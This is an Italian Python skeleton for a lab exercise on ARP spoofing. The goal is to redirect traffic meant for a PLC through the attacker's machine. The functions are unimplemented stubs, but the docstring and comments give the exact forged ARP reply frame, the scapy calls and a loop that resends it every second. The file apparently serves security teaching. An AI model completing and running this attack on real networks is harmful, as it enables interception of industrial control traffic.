#!/usr/bin/env python3
"""Esercizio 1 — ARP spoofing (da completare).

Obiettivo: dire alla vittima che l'indirizzo IP del PLC si trova al TUO MAC,
così il traffico destinato al PLC passa da te.

Uso:
    python3 /app/arp_spoof.py --victim <ip-vittima> --spoof <ip-del-plc> \
        --iface eth0
    python3 /app/arp_spoof.py --victim <ip> --spoof <ip> --restore

Suggerimenti:
- `socket.gethostbyname()` converte hostname → IP;
- per il MAC usa `scapy.all.srp1` con una ARP request in broadcast;
- il frame da mandare è Ether(dst=victim_mac) / ARP(op=2, psrc=spoof_ip,
  hwsrc=my_mac, pdst=victim_ip, hwdst=victim_mac);
- il MAC vero del PLC serve per il ripristino: chiedilo alla rete.
"""

import argparse
import socket
import sys
import time

from scapy.all import ARP, Ether, get_if_hwaddr, sendp


def resolve(host):
    """TODO: hostname o IP -> IP."""
    raise NotImplementedError


def mac_of(ip, iface):
    """TODO: chiedi alla rete il MAC di `ip` (ARP request, srp1)."""
    raise NotImplementedError


def send_spoof(victim_ip, victim_mac, claimed_ip, claimed_mac, iface):
    """TODO: manda una ARP reply: `claimed_ip` è a `claimed_mac`."""
    raise NotImplementedError


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--victim", required=True)
    ap.add_argument("--spoof", required=True)
    ap.add_argument("--iface", default="eth0")
    ap.add_argument("--restore", action="store_true")
    args = ap.parse_args()

    # TODO:
    # 1. victim_ip = resolve(args.victim); claimed_ip = resolve(args.spoof)
    # 2. my_mac = get_if_hwaddr(args.iface)
    # 3. victim_mac = mac_of(victim_ip, args.iface)
    # 4. real_mac = mac_of(claimed_ip, args.iface)
    # 5. se --restore: manda 3 reply con real_mac ed esci
    # 6. altrimenti: in un while True, manda la reply con my_mac ogni 1 s
    raise NotImplementedError("completa i TODO")


if __name__ == "__main__":
    main()
